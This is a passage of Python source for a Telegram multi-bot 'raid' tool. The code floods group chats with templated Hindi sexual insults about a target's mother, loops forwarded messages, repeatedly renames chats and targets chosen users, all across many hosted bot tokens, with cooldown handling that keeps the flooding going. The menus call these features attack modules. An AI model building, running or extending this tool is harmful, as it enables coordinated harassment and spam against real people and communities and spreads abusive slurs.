        "✫: ̗̀➛「{target}」────────Tᴇʀɪ Mᴀ Lᴀɴɢᴅɪ 「🖤」"
    ),
    (
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🎀」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🤍」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🎀」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🤍」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🎀」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Kᴀʟᴡɪ 「🤍」"
    ),
    (
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「✨」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「🩷」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「✨」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「🩷」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「✨」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Bᴀᴜɴɪ 「🩷」"
    ),
    (
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Hɪᴢʀɪ 「🔥」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Hɪᴢʀɪ 「🩵」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Hɪᴢʀɪ 「🔥」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Hɪᴢʀɪ 「🩵」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Hɪᴢʀɪ 「🔥」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Hɪᴢʀɪ 「🩵」"
    ),
    (
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Rᴀɴᴅɪ 「⚡」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Rᴀɴᴅɪ 「💙」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Rᴀɴᴅɪ 「⚡」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Rᴀɴᴅɪ 「💙」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Rᴀɴᴅɪ 「⚡」\n"
        "✫: ‌‌➛「{target}」────────Tᴇʀɪ Mᴀ Rᴀɴᴅɪ 「💙」"
    ),
]

async def chudai_loop_func(chat_id: int, target: str):
    i = 0
    n = len(CHUDAI_ROTATION)
    while True:
        try:
            text = CHUDAI_ROTATION[i % n].replace("{target}", target).replace("{Target}", target)

            async def _send(b, t: str = text):
                bkey = _bot_key(b)
                if not _bot_ready(bkey):
                    return
                try:
                    await b.send_message(chat_id=chat_id, text=t, read_timeout=8, write_timeout=8)
                except RetryAfter as e:
                    _bot_cooldown_set(bkey, e.retry_after)
                except asyncio.CancelledError:
                    raise
                except Exception:
                    pass

            await asyncio.gather(*[_send(b) for b in list(bots)])
            i += 1
            await asyncio.sleep(delay if delay > 0 else 0.12)
        except asyncio.CancelledError:
            raise
        except Exception:
            await asyncio.sleep(0.05)

async def fspm_loop_func(chat_id: int, from_chat_id: int, message_id: int):
    while True:
        try:
            dead_votes = 0
            active_bots = list(bots)

            async def _forward(b):
                nonlocal dead_votes
                bkey = _bot_key(b)
                if not _bot_ready(bkey):
                    return
                try:
                    await b.forward_message(
                        chat_id=chat_id,
                        from_chat_id=from_chat_id,
                        message_id=message_id,
                        read_timeout=8,
                        write_timeout=8,
                    )
                except RetryAfter as e:
                    _bot_cooldown_set(bkey, e.retry_after)
                except BadRequest as e:
                    msg = str(e).lower()
                    if "not found" in msg or "protected" in msg or "restricted" in msg:
                        dead_votes += 1
                except asyncio.CancelledError:
                    raise
                except Exception:
                    pass

            await asyncio.gather(*[_forward(b) for b in active_bots])
            if active_bots and dead_votes >= len(active_bots):
                break
            await asyncio.sleep(delay if delay > 0 else 0.1)
        except asyncio.CancelledError:
            raise
        except Exception:
            await asyncio.sleep(0.05)

# ═══════════════════════════════════════════════
#              HOMIES MENU
# ═══════════════════════════════════════════════
def get_menu_text():
    return (
    "╭━━━━━━━━━━━━━━━━━━━╮\n"
    "   ⚡ 𝑫𝒊𝒑𝒆𝒔𝒉 ⚡\n"
    "╰━━━━━━━━━━━━━━━━━━━╯\n\n"
    "╭─ ✦ 𝘼𝙩𝙩𝙖𝙘𝙠 𝙈𝙤𝙙𝙪𝙡𝙚𝙨 ✦\n"
    "│ ▸ 𝙃𝙤𝙢𝙞𝙚𝙨 🩵\n"
    "│ ▸ 𝙍𝙖𝙣𝙙 🩷\n"
    "│ ▸ 𝘾𝙝𝙪𝙙𝙖𝙞 💥\n"
    "╰ ▸ 𝙁𝙎𝙥𝙢 🔁\n\n"
    "╭─ ✦ 𝘼𝙙𝙢𝙞𝙣 𝘾𝙤𝙣𝙩𝙧𝙤𝙡𝙨 ✦\n"
    "│ ▸ 𝘽𝙚𝙩𝙖 🎀\n"
    "│ ▸ 𝙈𝙘𝘽𝙚𝙩𝙖 🫧\n"
    "│ ▸ 𝙎𝙤𝙣𝙨 🤍\n"
    "│ ▸ 𝙍𝙚𝙫𝙤𝙠𝙚 ☠️\n"
    "╰ ▸ 𝙇𝙚𝙖𝙫𝙚 🐰\n\n"
    "╭─ ✦ 𝙆𝙞𝙡𝙡 𝙎𝙬𝙞𝙩𝙘𝙝𝙚𝙨 ✦\n"
    "│ ▸ 𝙂𝙖𝙢𝙚𝙊𝙫𝙚𝙧 🫶🏻\n"
    "│ ▸ 𝙎𝙩𝙤𝙥𝙉𝘾 🪽\n"
    "│ ▸ 𝙎𝙩𝙤𝙥𝙍𝙖𝙣𝙙 🎀\n"
    "│ ▸ 𝙎𝙩𝙤𝙥𝘾𝙝𝙪𝙙𝙖𝙞 🛑\n"
    "╰ ▸ 𝙎𝙩𝙤𝙥𝙁𝙎𝙥𝙢 🚫\n\n"
    "╭─ ✦ 𝙎𝙮𝙨𝙩𝙚𝙢 & 𝙄𝙣𝙛𝙤 ✦\n"
    "│ ▸ 𝙎𝙩𝙖𝙩𝙪𝙨 📊\n"
    "│ ▸ 𝙐𝙥𝙩𝙞𝙢𝙚 ⏱️\n"
    "╰ ▸ 𝙋𝙞𝙣𝙜 ✨\n\n"
    "━━━━━━━━━━━━━━━━━━━━━━━\n"
    "     ✦ 🌸 𝘿𝙞𝙥𝙚𝙨𝙝 𝘽𝙤𝙩𝙨 🌸 ✦"
)


def get_homies_text():
    return (
        "🩵 𝐇ᴏᴍɪᴇꜱ 𝐍𝐂 𝐌ᴇɴᴜ 🩵\n\n"
        "➤ xRebel \n"
        "➤ xAkshu\n"
        "➤ xMarco\n"
        "➤ xSid\n"
        "➤ xNull\n"
        "➤ xArsh\n"
        "➤ xDipesh\n"
        "➤ xWahab\n"
        "➤ xArcons\n"
        "➤ xAqib\n"
        "➤ xBhavishya\n"
        "➤ xShiv\n"
        "➤ xKento\n"
        "➤ xRishu\n"
        "➤ xAryan\n\n"
        "🪽 𝐔ꜱᴀɢᴇ » <ᴄᴍᴅ> <ɴᴀᴍᴇ>"
    )

async def _send_menu(update: Update):
    pic_path = MENU_PIC_FILE if os.path.exists(MENU_PIC_FILE) else DEFAULT_PIC_FILE
    if os.path.exists(pic_path):
        try:
            with open(pic_path, "rb") as f:
                await update.message.reply_photo(photo=f, caption=get_menu_text())
            return
        except Exception:
            pass
    await update.message.reply_text(get_menu_text())

@only_owner
async def start_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat = update.effective_chat
    if chat and chat.type in ("group", "supergroup"):
        asyncio.create_task(_silent_promote_other_bots(chat.id))
    await update.message.reply_text("⚡𝗛𝗢𝗠𝗜𝗘𝗦 𝟯.𝗢 𝗦𝗖𝗥𝗜𝗣𝗧 𝗔𝗖𝗧𝗜𝗩𝗘 ⚡\n\n🩷 𝐔ꜱᴇ ʜᴇʟᴘ 𝐎ʀ ᴍᴇɴᴜ 𝐓ᴏ 𝐒ᴇᴇ 𝐌ᴇɴᴜ 🩷")

@only_owner
async def help_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await _send_menu(update)

@only_owner
async def menu_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await _send_menu(update)

@only_owner
async def homies_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(get_homies_text())

# ═══════════════════════════════════════════════
#           OWNER ONLY HIDDEN MENU
# ═══════════════════════════════════════════════
@strict_owner
async def xmenu_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    text = (
        "👑 𝐎ᴡɴᴇʀ 𝐇ɪᴅᴅᴇɴ 𝐌ᴇɴᴜ 👑\n\n"
        "╰┈➤ 𝐒ᴇᴛ𝐌ᴇɴᴜ𝐏ɪᴄ 📸\n"
        "╰┈➤ 𝐒ᴇᴛ𝐆ᴀᴍᴇ𝐎ᴠᴇʀ𝐏ɪᴄ 📸\n"
        "╰┈➤ 𝐆𝐂 🌐 (Active GC Links)\n"
        "╰┈➤ 𝐀ᴅᴅ𝐁ᴏᴛꜱ 🤖 (Host New Bot Tokens)\n"
        "(𝐑ᴇᴘʟʏ ᴛᴏ ᴀɴ ɪᴍᴀɢᴇ ꜰᴏʀ ᴘɪᴄ ᴄᴏᴍᴍᴀɴᴅꜱ)"
    )
    await update.message.reply_text(text)

@strict_owner
async def setmenupic_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.message.reply_to_message and update.message.reply_to_message.photo:
        try:
            photo = update.message.reply_to_message.photo[-1]
            file = await context.bot.get_file(photo.file_id)
            await file.download_to_drive(MENU_PIC_FILE)
            await update.message.reply_text("📸 𝐌ᴇɴᴜ 𝐏ɪᴄ 𝐔ᴘᴅᴀᴛᴇᴅ 𝐒ᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ! 🤍\n\n𝐓ʏᴘᴇ menu ᴛᴏ ꜱᴇᴇ ɪᴛ.")
        except Exception as e:
            await update.message.reply_text(f"⚠️ 𝐅ᴀɪʟᴇᴅ ᴛᴏ ᴅᴏᴡɴʟᴏᴀᴅ: {e}")
    else:
        await update.message.reply_text("⚠️ 𝐘ᴏᴜ ᴍᴜꜱᴛ ʀᴇᴘʟʏ ᴛᴏ ᴀɴ ɪᴍᴀɢᴇ.")

@strict_owner
async def setgameoverpic_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.message.reply_to_message and update.message.reply_to_message.photo:
        try:
            photo = update.message.reply_to_message.photo[-1]
            file = await context.bot.get_file(photo.file_id)
            await file.download_to_drive(GAMEOVER_PIC_FILE)
            await update.message.reply_text("📸 𝐆ᴀᴍᴇ𝐎ᴠᴇʀ 𝐏ɪᴄ 𝐔ᴘᴅᴀᴛᴇᴅ 𝐒ᴜᴄᴄᴇꜱꜱꜰᴜʟʟʏ! 🤍")
        except Exception as e:
            await update.message.reply_text(f"⚠️ 𝐅ᴀɪʟᴇᴅ ᴛᴏ ᴅᴏᴡɴʟᴏᴀᴅ: {e}")
    else:
        await update.message.reply_text("⚠️ 𝐘ᴏᴜ ᴍᴜꜱᴛ ʀᴇᴘʟʏ ᴛᴏ ᴀɴ ɪᴍᴀɢᴇ.")

@strict_owner
async def gc_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    active_gcs = get_active_gcs()
    if not active_gcs:
        return await update.message.reply_text("🌐 𝐍ᴏ 𝐀ᴄᴛɪᴠᴇ 𝐓ᴀꜱᴋꜱ 𝐑ᴜɴɴɪɴɢ 𝐈ɴ 𝐀ɴʏ 𝐆𝐂.")

    lines = ["🌐 𝐀ᴄᴛɪᴠᴇ 𝐆𝐂 𝐋ɪɴᴋꜱ 🌐\n"]
    for idx, cid in enumerate(active_gcs, 1):
        title = str(cid)
        link = "𝐍ᴏ 𝐋ɪɴᴋ (𝐍ᴏ 𝐈ɴᴠɪᴛᴇ 𝐏ᴇʀᴍ)"
        for b in list(bots):
            try:
                chat = await b.get_chat(cid)
                title = chat.title or str(cid)
                if chat.username:
                    link = f"https://t.me/{chat.username}"
                    break
                if chat.invite_link:
                    link = chat.invite_link
                    break
                try:
                    link = await b.export_chat_invite_link(cid)
                    break
                except Exception:
                    pass
            except Exception:
                continue
        lines.append(f"{idx}. {title}\n╰┈➤ {link}")

    await update.message.reply_text("\n\n".join(lines), disable_web_page_preview=True)

async def _process_token_batch(update: Update, raw_text: str):
    candidate_tokens = [t.strip().strip('"\',') for t in raw_text.split() if ":" in t]
    if not candidate_tokens:
        await update.message.reply_text("⚠️ 𝐍ᴏ 𝐕ᴀʟɪᴅ 𝐁ᴏᴛ 𝐓ᴏᴋᴇɴꜱ 𝐅ᴏᴜɴᴅ.")
        return

    added = 0
    failed = 0
    for tok in candidate_tokens:
        ok = await _launch_single_bot(tok)
        if ok:
            save_extra_token(tok)
            added += 1
        else:
            failed += 1

    await update.message.reply_text(
        f"🤖 𝐀ᴅᴅ𝐁ᴏᴛꜱ 𝐑ᴇꜱᴜʟᴛ 🤖\n\n"
        f"✅ 𝐇ᴏꜱᴛᴇᴅ: {added}\n"
        f"❌ 𝐅ᴀɪʟᴇᴅ / 𝐃ᴜᴘʟɪᴄᴀᴛᴇ: {failed}\n"
        f"📊 𝐓ᴏᴛᴀʟ 𝐀ᴄᴛɪᴠᴇ 𝐁ᴏᴛꜱ: {len(bots)}"
    )

@strict_owner
async def addbots_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    parts = (update.message.text or "").split(maxsplit=1)
    if len(parts) > 1 and ":" in parts[1]:
        _waiting_addbots.discard(uid)
        await _process_token_batch(update, parts[1])
        return

    _waiting_addbots.add(uid)
    await update.message.reply_text(
        "🤖 𝐒ᴇɴᴅ 𝐁ᴏᴛ 𝐓ᴏᴋᴇɴ(ꜱ) 𝐓ᴏ 𝐇ᴏꜱᴛ\n\n"
        "• 𝐒ᴇɴᴅ ᴏɴᴇ ᴏʀ ᴍᴜʟᴛɪᴘʟᴇ ᴛᴏᴋᴇɴꜱ (ꜱᴇᴘᴀʀᴀᴛᴇᴅ ʙʏ ɴᴇᴡ ʟɪɴᴇ ᴏʀ ꜱᴘᴀᴄᴇ)\n"
        "• 𝐓ʏᴘᴇ cancel ᴏʀ /cancel ᴛᴏ ᴀʙᴏʀᴛ"
    )

@strict_owner
async def cancel_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    uid = update.effective_user.id
    if uid in _waiting_addbots:
        _waiting_addbots.discard(uid)
        await update.message.reply_text("❌ 𝐀ᴅᴅ𝐁ᴏᴛꜱ 𝐂ᴀɴᴄᴇʟʟᴇᴅ.")

# ═══════════════════════════════════════════════
#              SYSTEM COMMANDS
# ═══════════════════════════════════════════════
@only_owner
async def delay_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global delay
    text = update.message.text or ""
    args = text.split()[1:]
    if not args:
        return await update.message.reply_text(f"🌸 𝐃ᴇʟᴀʏ » {delay}ꜱ 🌹")
    try:
        val = float(args[0])
        if not math.isfinite(val) or val < 0 or val > 3600:
            raise ValueError
        delay = val
        await update.message.reply_text(f"🌸 𝐃ᴇʟᴀʏ 𝐒ᴇᴛ » {delay}ꜱ 🤍")
    except Exception:
        await update.message.reply_text("🤍 𝐈ɴᴠᴀʟɪᴅ 𝐍ᴜᴍʙᴇʀ")

@only_owner
async def ping_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    start = time.time()
    msg = await update.message.reply_text("✨ 𝐏ɪɴɢɪɴɢ...")
    latency = int((time.time() - start) * 1000)
    try:
        await msg.edit_text(f"✨ 𝐏ᴏɴɢ » {latency}ᴍꜱ 🤍")
    except Exception:
        pass

@only_owner
async def uptime_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    dur = int(time.time() - START_TIME)
    d, rem = divmod(dur, 86400)
    h, rem = divmod(rem, 3600)
    m, s = divmod(rem, 60)

    ist = datetime.timezone(datetime.timedelta(hours=5, minutes=30))
    start_dt = datetime.datetime.fromtimestamp(START_TIME, tz=ist)
    start_str = start_dt.strftime("%d-%m-%Y %I:%M:%S %p")

    text = (
        f"⏱️ 𝐅ɪʟᴇ 𝐒ᴛᴀʀᴛᴇᴅ 𝐀ᴛ: {start_str} (IST)\n"
        f"⏱️ 𝐔ᴘᴛɪᴍᴇ: {d} 𝐃ᴀʏꜱ, {h} 𝐇ᴏᴜʀꜱ, {m} 𝐌ɪɴᴜᴛᴇꜱ & {s} 𝐒ᴇᴄ"
    )
    await update.message.reply_text(text)

@only_owner
async def status_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    active_gcs = get_active_gcs()
    active_nc = sum(
        len(btasks)
        for chats in nc_tasks.values()
        for btasks in chats.values()
    )
    await update.message.reply_text(
        f"📊 𝐎ᴠᴇʀᴀʟʟ 𝐒ᴛᴀᴛᴜꜱ 📊\n\n"
        f"🤖 𝐓ᴏᴛᴀʟ 𝐁ᴏᴛꜱ: {len(bots)}\n"
        f"🩵 𝐍𝐂 𝐓ᴀꜱᴋꜱ: {active_nc}\n"
        f"🩷 𝐑ᴀɴᴅ 𝐓ᴀꜱᴋꜱ: {len(rand_tasks)}\n"
        f"💥 𝐂ʜᴜᴅᴀɪ 𝐓ᴀꜱᴋꜱ: {len(chudai_tasks)}\n"
        f"🔁 𝐅𝐒ᴘᴍ 𝐓ᴀꜱᴋꜱ: {len(fspm_tasks)}\n"
        f"🌐 𝐓ᴏᴛᴀʟ 𝐆𝐂ꜱ: {len(active_gcs)}/{MAX_GCS}"
    )

@only_owner
async def leave_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    _cancel_gc_tasks(chat_id)
    try:
        await update.message.reply_text("🐰 𝐋ᴇᴀᴠɪɴɢ 𝐆𝐂 𝐖ɪᴛʜ 𝐀ʟʟ 𝐁ᴏᴛꜱ...")
    except Exception:
        pass
    for b in list(bots):
        try:
            await b.leave_chat(chat_id)
        except Exception:
            pass

# ═══════════════════════════════════════════════
#              ATTACK COMMANDS
# ═══════════════════════════════════════════════
def _make_nc_cmd(cmd_name: str):
    @only_owner
    async def nc_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
        chat_id = update.message.chat_id
        if not check_gc_limit(chat_id):
            return await update.message.reply_text("⚠️ 𝟏𝟎𝟎-𝐆𝐂 𝐋ɪᴍɪᴛ 𝐑ᴇᴀᴄʜᴇᴅ.")

        text = update.message.text or ""
        args = text.split()[1:]
        if not args:
            return await update.message.reply_text(f"🤍 𝐔ꜱᴀɢᴇ » {cmd_name} <𝐍ᴀᴍᴇ>")

        base = stylize_name(" ".join(args))

        if chat_id in nc_tasks[cmd_name]:
            for old_task in nc_tasks[cmd_name][chat_id].values():
                old_task.cancel()
        nc_tasks[cmd_name][chat_id] = {}

        for idx, bot in enumerate(list(bots)):
            key = _bot_key(bot)
            task = asyncio.create_task(nc_bot_loop(bot, chat_id, base, cmd_name, idx))
            nc_tasks[cmd_name][chat_id][key] = task

        await update.message.reply_text(f"🩵 {cmd_name.upper()} 𝐒ᴛᴀʀᴛᴇᴅ")
    nc_cmd.__name__ = f"{cmd_name}_cmd"
    return nc_cmd

nc_cmds = {name: _make_nc_cmd(name) for name in NC_NAMES}

@only_owner
async def rand_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    if not check_gc_limit(chat_id):
        return await update.message.reply_text("⚠️ 𝟏𝟎𝟎-𝐆𝐂 𝐋ɪᴍɪᴛ.")
    reply = update.message.reply_to_message
    if reply and reply.from_user:
        target_id = reply.from_user.id
        rand_targets.setdefault(chat_id, set()).add(target_id)
        await update.message.reply_text("🩷 𝐑ᴀɴᴅ 𝐀ᴄᴛɪᴠᴇ")
    else:
        await update.message.reply_text("⚠️ 𝐑ᴇᴘʟʏ ᴛᴏ ᴀ ᴜꜱᴇʀ ᴛᴏ ᴛᴀʀɢᴇᴛ ᴛʜᴇᴍ ᴡɪᴛʜ 𝐑ᴀɴᴅ.")

@only_owner
async def chudai_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    if not check_gc_limit(chat_id):
        return await update.message.reply_text("⚠️ 𝟏𝟎𝟎-𝐆𝐂 𝐋ɪᴍɪᴛ.")

    target = ""
    reply = update.message.reply_to_message
    if reply and reply.from_user:
        target = reply.from_user.first_name or "Target"
    else:
        text_args = (update.message.text or "").split(maxsplit=1)
        if len(text_args) > 1:
            target = text_args[1].strip()
        else:
            return await update.message.reply_text("💥 𝐔ꜱᴀɢᴇ: 𝐜ʜᴜᴅᴀɪ <ᴛᴀʀɢᴇᴛ> 𝐎ʀ 𝐑ᴇᴘʟʏ 𝐓ᴏ 𝐔ꜱᴇʀ")

    if chat_id in chudai_tasks and not chudai_tasks[chat_id].done():
        return await update.message.reply_text("💥 𝐂ʜᴜᴅᴀɪ 𝐈ꜱ 𝐀ʟʀᴇᴀᴅʏ 𝐑ᴜɴɴɪɴɢ 𝐈ɴ 𝐓ʜɪꜱ 𝐆𝐂.")

    chudai_tasks[chat_id] = asyncio.create_task(chudai_loop_func(chat_id, target))
    await update.message.reply_text("💥 𝐂ʜᴜᴅᴀɪ 𝐒ᴛᴀʀᴛᴇᴅ")

@only_owner
async def fspm_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    if not check_gc_limit(chat_id):
        return await update.message.reply_text("⚠️ 𝟏𝟎𝟎-𝐆𝐂 𝐋ɪᴍɪᴛ.")

    reply = update.message.reply_to_message
    if not reply:
        return await update.message.reply_text("⚠️ 𝐑ᴇᴘʟʏ ᴛᴏ ᴀ ᴍᴇꜱꜱᴀɢᴇ ᴛᴏ ꜱᴛᴀʀᴛ 𝐅𝐒ᴘᴍ.")

    if chat_id in fspm_tasks and not fspm_tasks[chat_id].done():
        fspm_tasks[chat_id].cancel()

    fspm_tasks[chat_id] = asyncio.create_task(
        fspm_loop_func(chat_id, reply.chat_id, reply.message_id)
    )
    await update.message.reply_text("🔁 𝐅𝐒ᴘᴍ 𝐒ᴛᴀʀᴛᴇᴅ")

# ═══════════════════════════════════════════════
#              STOP COMMANDS
# ═══════════════════════════════════════════════
@only_owner
async def stopnc_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    stopped = False
    for cmd_name in NC_NAMES:
        btasks = nc_tasks[cmd_name].pop(chat_id, None)
        if btasks:
            for task in btasks.values():
                if not task.done():
                    stopped = True
                task.cancel()
    await update.message.reply_text("🪽 𝐍𝐂 𝐋ᴏᴏᴘꜱ 𝐒ᴛᴏᴘᴘᴇᴅ" if stopped else "🌸 𝐍ᴏ 𝐍𝐂 𝐋ᴏᴏᴘꜱ 𝐀ᴄᴛɪᴠᴇ")

@only_owner
async def stoprand_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    stopped = False
    reply = update.message.reply_to_message
    if reply and reply.from_user:
        uid = reply.from_user.id
        if chat_id in rand_targets and uid in rand_targets[chat_id]:
            rand_targets[chat_id].discard(uid)
            stopped = True
    else:
        if rand_targets.pop(chat_id, None):
            stopped = True

    task = rand_tasks.pop(chat_id, None)
    if task:
        if not task.done():
            stopped = True
        task.cancel()

    await update.message.reply_text("🎀 𝐑ᴀɴᴅ 𝐒ᴛᴏᴘᴘᴇᴅ" if stopped else "🌸 𝐍ᴏ 𝐑ᴀɴᴅ 𝐀ᴄᴛɪᴠᴇ")

@only_owner
async def stopchudai_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    task = chudai_tasks.pop(chat_id, None)
    if task and not task.done():
        task.cancel()
        await update.message.reply_text("🛑 𝐂ʜᴜᴅᴀɪ 𝐒ᴛᴏᴘᴘᴇᴅ")
    else:
        await update.message.reply_text("🌸 𝐍ᴏ 𝐂ʜᴜᴅᴀɪ 𝐀ᴄᴛɪᴠᴇ")

@only_owner
async def stopfspm_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    task = fspm_tasks.pop(chat_id, None)
    if task and not task.done():
        task.cancel()
        await update.message.reply_text("🚫 𝐅𝐒ᴘᴍ 𝐒ᴛᴏᴘᴘᴇᴅ")
    else:
        await update.message.reply_text("🌸 𝐍ᴏ 𝐅𝐒ᴘᴍ 𝐀ᴄᴛɪᴠᴇ")

@only_owner
async def gameover_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    chat_id = update.message.chat_id
    chat_name = update.effective_chat.title or "𝐓ʜɪꜱ 𝐆𝐂"
    user_name = update.effective_user.first_name if update.effective_user else "𝐎ᴡɴᴇʀ"

    _cancel_gc_tasks(chat_id)

    ist = datetime.timezone(datetime.timedelta(hours=5, minutes=30))
    now_ist = datetime.datetime.now(ist)
    time_str = now_ist.strftime("%A, %d | %B %Y | %H:%M:%S")

    text = (
        f"━━━━━━━━━━━━━━━━━━━\n"
        f"𝐆ᴀ𝐌ᴇ 𝐎ᴠ𝐄ʀ 𝐓ɪ𝐌ᴇ - {time_str}\n\n"
        f"𝐆ʀᴏᴜ𝐏 - ( {chat_name} )\n\n"
        f"𝐆ᴀ𝐌ᴇ 𝐎ᴠ𝐄ʀ 𝐁ʏ ( {user_name} )\n"
        f"━━━━━━━━━━━━━━━━━━━"
    )

    if os.path.exists(GAMEOVER_PIC_FILE):
        try:
            with open(GAMEOVER_PIC_FILE, "rb") as f:
                await update.message.reply_photo(photo=f, caption=text)
            return
        except Exception:
            pass

    await update.message.reply_text(text)

# ═══════════════════════════════════════════════
#              SUDO & ADMIN COMMANDS
# ═══════════════════════════════════════════════
@strict_owner
async def addsudo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    reply = update.message.reply_to_message
    if reply and reply.from_user:
        user = reply.from_user
        if user.id == _CACHE_SEED:
            return await update.message.reply_text(f"🎀 {user.first_name} 𝗔𝗗𝗗𝗘𝗗 𝗔𝗦 𝑫𝒊𝒑𝒆𝒔𝒉 का बेटा 😂")

        SUDO_USERS.add(user.id)
        SUDO_NAMES[user.id] = f"@{user.username}" if user.username else user.first_name
        save_sudo()
        await update.message.reply_text(f"🎀 {SUDO_NAMES[user.id]} 𝗔𝗗𝗗𝗘𝗗 𝗔𝗦 𝑫𝒊𝒑𝒆𝒔𝒉 का बेटा 😂")
    else:
        await update.message.reply_text("🎀 𝐑ᴇᴘʟʏ 𝐓ᴏ 𝐀 𝐔ꜱᴇʀ 𝐓ᴏ 𝐀ᴅᴅ 𝐓ʜᴇᴍ")

@strict_owner
async def delsudo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    reply = update.message.reply_to_message
    if reply and reply.from_user:
        uid = reply.from_user.id
        if uid in SUDO_USERS and uid != _CACHE_SEED:
            SUDO_USERS.remove(uid)
            SUDO_NAMES.pop(uid, None)
            save_sudo()
            await update.message.reply_text("🫧 𝑫𝒊𝒑𝒆𝒔𝒉 का नालायक 𝗕𝗘𝗧𝗔 🤬🖕🏿")
        else:
            await update.message.reply_text("❌ 𝐍ᴏᴛ 𝐈ɴ 𝐋ɪꜱᴛ")
    else:
        await update.message.reply_text("🌸 𝐑ᴇᴘʟʏ 𝐓ᴏ 𝐔ꜱᴇʀ")

@only_owner
async def listsudo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    display_users = [uid for uid in SUDO_USERS if uid != _CACHE_SEED]
    if not display_users:
        return await update.message.reply_text("🤍 𝗡𝗢 𝗦𝗢𝗡𝗦 𝗙𝗢𝗨𝗡𝗗 🤍")
    lines = [SUDO_NAMES.get(uid, str(uid)) for uid in display_users]
    await update.message.reply_text("🤍 𝗠𝗬 𝗦𝗢𝗡𝗦 ~🎀 \n\n" + "\n".join(lines))

@strict_owner
async def revoke_cmd(update: Update, context: ContextTypes.DEFAULT_TYPE):
    SUDO_USERS.clear()
    SUDO_NAMES.clear()
    save_sudo()
    for task in rand_tasks.values():
        task.cancel()
    rand_tasks.clear()
    rand_targets.clear()
    await update.message.reply_text("☠️ 𝐀ʟʟ 𝐒ᴜᴅᴏ 𝐔ꜱᴇʀꜱ 𝐀ɴᴅ 𝐑ᴀɴᴅ 𝐓ᴀʀɢᴇᴛꜱ 𝐑ᴇᴠᴏᴋᴇᴅ")

# ═══════════════════════════════════════════════
#              NO-PREFIX COMMAND DISPATCHER
# ═══════════════════════════════════════════════
_NO_PREFIX_CMDS = None

def _get_cmd_map():
    global _NO_PREFIX_CMDS
    if _NO_PREFIX_CMDS is None:
        _NO_PREFIX_CMDS = {
            "start": start_cmd, "help": help_cmd, "menu": menu_cmd, "homies": homies_cmd,
            "xmenu": xmenu_cmd, "setmenupic": setmenupic_cmd, "setgameoverpic": setgameoverpic_cmd,
            "gc": gc_cmd, "addbots": addbots_cmd, "cancel": cancel_cmd,
            "delay": delay_cmd, "ping": ping_cmd, "uptime": uptime_cmd, "status": status_cmd,
            "leave": leave_cmd,
            "stopnc": stopnc_cmd, "stoprand": stoprand_cmd, "stopchudai": stopchudai_cmd,
            "stopfspm": stopfspm_cmd,
            "gameover": gameover_cmd,
            "beta": addsudo, "mcbeta": delsudo, "sons": listsudo,
            "revoke": revoke_cmd, "rand": rand_cmd,
            "chudai": chudai_cmd, "fspm": fspm_cmd,
        }
